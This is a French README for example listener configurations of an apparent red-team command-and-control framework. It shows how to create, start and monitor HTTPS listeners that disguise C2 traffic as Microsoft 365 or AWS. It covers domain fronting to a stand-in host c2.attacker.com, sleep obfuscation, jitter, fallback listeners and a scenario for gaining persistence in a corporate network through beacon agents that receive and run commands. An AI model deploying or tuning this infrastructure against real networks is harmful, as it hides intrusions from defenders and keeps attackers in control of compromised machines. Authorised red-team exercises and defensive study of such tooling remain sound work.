# Listener Examples - Guide d'Utilisation

## 📋 Fichiers d'Exemple

Ce dossier contient des configurations prêtes à l'emploi pour déployer des listeners avancés.

### Configurations Disponibles

#### 1. `listener_ms365_advanced.json` - Microsoft 365 Profile
**Type:** HTTPS  
**Port:** 443 (standard)  
**Domain Fronting:** office365.com → c2.attacker.com  
**Profil:** MS365

**Cas d'usage:**
- Masquerade du trafic C2 comme Microsoft 365
- Entreprises utilisant Microsoft 365
- Bypass des contrôles de contenu
- Domain fronting pour cacher le C2 réel

**Caractéristiques:**
- 6 URIs variées (auth, autodiscover, OWA, graph)
- 4 User-Agents (Windows, Firefox, Outlook iOS, IE)
- Custom headers MS365
- TLS 1.3 avec encryption AES-256-GCM
- Sleep obfuscation (Ekko)
- Jitter 35%

**Utilisation:**
```bash
# Créer le listener
python listener_cli.py create examples/listener_ms365_advanced.json

# Output: Listener created successfully with ID listener_abc123

# Démarrer
python listener_cli.py start listener_abc123

# Vérifier
python listener_cli.py stats listener_abc123
```

---

#### 2. `listener_aws_basic.json` - Amazon AWS Profile
**Type:** HTTPS  
**Port:** 8443 (non-standard)  
**Domain Fronting:** amazonaws.com → fallback.c2.attacker.com  
**Profil:** Amazon

**Cas d'usage:**
- Masquerade du trafic C2 comme AWS
- Entreprises utilisant AWS
- Fallback listener (port alternatif)
- Infrastructure cloud

**Caractéristiques:**
- 5 URIs variées (health, metadata, ping, agents)
- 4 User-Agents (aws-cli, cfn-bootstrap, curl, java)
- Beacon interval 10s (plus lent que MS365)
- Jitter 20%
- Pas de sleep obfuscation
- TLS 1.2 (compatible)

**Utilisation:**
```bash
# Créer le listener
python listener_cli.py create examples/listener_aws_basic.json

# Démarrer
python listener_cli.py start listener_<ID>

# Voir statistiques
python listener_cli.py stats listener_<ID>
```

---

## 🚀 Quickstart: Déploiement Complet

### Step 1: Setup Initial
```bash
cd /path/to/Red_Team_Persistence-main/server

# Vérifier que le serveur est lancé
curl http://localhost:8000/api/docs
```

### Step 2: Créer les Listeners
```bash
# Terminal 1: Créer listener MS365 primaire
python listener_cli.py create examples/listener_ms365_advanced.json

# Terminal 1: Créer listener AWS fallback
python listener_cli.py create examples/listener_aws_basic.json

# Terminal 1: Afficher tous les listeners
python listener_cli.py list
```

**Output attendu:**
```
📋 Available listeners:
┌──────────────────────────────────────────────────────────┐
│ ID       │ Name                    │ Status  │ Profile   │
├──────────┼──────────┬──────────────┼─────────┼───────────┤
│ listener │ MS365... │ offline     │ ms365   │
│ listener │ AWS...   │ offline     │ amazon  │
└──────────┴──────────┴──────────────┴─────────┴───────────┘
```

### Step 3: Démarrer les Listeners
```bash
# Démarrer MS365 listener
python listener_cli.py start listener_<MS365_ID>

# Démarrer AWS listener
python listener_cli.py start listener_<AWS_ID>

# Vérifier le résumé
python listener_cli.py summary
```

**Output:**
```
📊 Listener Summary:
  Total Listeners: 2
  Online: 2
  Offline: 0
  Total Agents: 0
  Total Tasks: 0
```

---

## 🔧 Personnaliser une Configuration

### Créer votre propre configuration

**Étape 1:** Copier une configuration existante
```bash
cp examples/listener_ms365_advanced.json my_listener.json
```

**Étape 2:** Éditer le fichier avec vos paramètres
```json
{
  "name": "My Custom Listener",
  "protocol": "https",
  "host": "0.0.0.0",
  "port": 9443,
  "profile": "custom",
  "config": {
    "http_config": {
      "method": "POST",
      "uris": ["/api/custom", "/status"],
      "user_agents": ["MyCustomUA/1.0"],
      "headers": {
        "X-Custom-Header": "value"
      }
    }
  }
}
```

**Étape 3:** Créer le listener
```bash
python listener_cli.py create my_listener.json
```

---

## 📊 Monitoring en Temps Réel

### Dashboard Simple
```bash
# Afficher les listeners et leur état toutes les 5 secondes
watch 'python listener_cli.py list'
```

### Monitoring Détaillé avec jq
```bash
# Afficher agents connectés par listener
curl http://localhost:8000/api/listeners | \
  jq '.[] | {name: .name, agents: .stats.agents_connected, tasks: .stats.tasks_sent}'
```

### Script de Monitoring Automatique
```bash
#!/bin/bash
while true; do
  clear
  echo "=== C2 Listener Status - $(date) ==="
  python listener_cli.py summary
  echo ""
  echo "=== Listeners ==="
  python listener_cli.py list
  sleep 5
done
```

---

## 🎯 Casos d'Utilisation Avancés

### Scenario 1: Red Team - Réseau Corporatif

**Objectif:** Établir la persistence dans un réseau corporatif Microsoft 365

```bash
# 1. Créer listener MS365 (imite office365.com)
python listener_cli.py create examples/listener_ms365_advanced.json

# 2. Générer beacon Agent avec config MS365
# (Les agents beacon se connecteront au listener)

# 3. Monitorer les connexions
watch 'python listener_cli.py stats <LISTENER_ID>'

# 4. Une fois compromise, l'agent beacon:
# - Se registre auprès du listener
# - Reçoit des tâches (commands)
# - Exécute la persistence
# - Reporte les résultats
```

### Scenario 2: Falllback Listeners (Résilience)

```bash
# 1. Déployer MS365 listener primaire (port 443)
python listener_cli.py create examples/listener_ms365_advanced.json

# 2. Déployer AWS listener fallback (port 8443)
python listener_cli.py create examples/listener_aws_basic.json

# 3. Si le premier fail, les agents se reconnectent au second
# (À configurer dans le beacon agent)
```

### Scenario 3: Multi-Profile Evasion

```bash
# 1. Créer plusieurs listeners avec différents profils
python listener_cli.py create examples/listener_ms365_advanced.json
python listener_cli.py create examples/listener_aws_basic.json

# 2. Configurer les agents pour rotation entre listeners
# (Voir beacon.py pour configuration)

# 3. Voir le load-balancing
watch 'python listener_cli.py list'
```

---

## 🔐 Sécurité & Best Practices

### 1. Certificats SSL/TLS
```bash
# Générer auto-signé:
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365 -nodes

# Mettre à jour le config JSON:
{
  "cert_file": "/path/to/cert.pem",
  "key_file": "/path/to/key.pem"
}
```

### 2. Proxy Support
```json
{
  "proxy_config": {
    "enabled": true,
    "proxy_type": "http",
    "host": "proxy.company.com",
    "port": 8080,
    "username": "user",
    "password": "pass"
  }
}
```

### 3. Domain Fronting
```json
{
  "domain_fronting_config": {
    "enabled": true,
    "front_domain": "legitimate.com",
    "real_domain": "c2.attacker.com"
  }
}
```

### 4. Encryption
```json
{
  "encryption_config": {
    "encryption_type": "aes-256-gcm",
    "generate_key": true,
    "hmac_enabled": true
  }
}
```

---

## 🐛 Troubleshooting

### Erreur: "Port already in use"
```bash
# Vérifier les processus utilisant le port
lsof -i :443
netstat -tulpn | grep 443

# Utiliser un port différent dans le config

# Ou tuer le processus (attention!)
kill -9 <PID>
```

### Listener Offline
```bash
# Voir les erreurs
python listener_cli.py errors <LISTENER_ID>

# Redémarrer
python listener_cli.py restart <LISTENER_ID>

# Vérifier les logs du serveur
tail -f /path/to/server.log
```

### Agents ne se connectent pas
```bash
# 1. Vérifier que le listener est online
python listener_cli.py list

# 2. Vérifier le port est accessible
telnet localhost 443

# 3. Vérifier la config du beacon agent
# (S'assurer que "callback_host" et "callback_port" correspondent)

# 4. Vérifier les headers HTTP
python listener_cli.py show <LISTENER_ID> | jq '.config.http_config'
```

---

## 📈 Monitoring Avancé

### Export/Import pour Backup
```bash
# Exporter toutes les configs
for id in $(curl -s http://localhost:8000/api/listeners | jq -r '.[].listener_id'); do
  python listener_cli.py export $id -o backup_$id.json
done

# Importer en cas de besoin
python listener_cli.py create backup_listener_abc123.json
```

### Historique Complet
```bash
# Voir l'historique des opérations
curl http://localhost:8000/api/listeners/history | jq '.'

# Filtrer par action
curl http://localhost:8000/api/listeners/history | jq '.[] | select(.action=="listener_started")'
```

---

## 📚 Documentation Complète

Pour guide complet, voir: **`../LISTENER_ADVANCED.md`**

Pour exemples CLI, voir: **`./listener_examples.sh`**

---

**Version:** 2.0  
**Dernière mise à jour:** Avril 2026  
**Status:** ✅ Production Ready
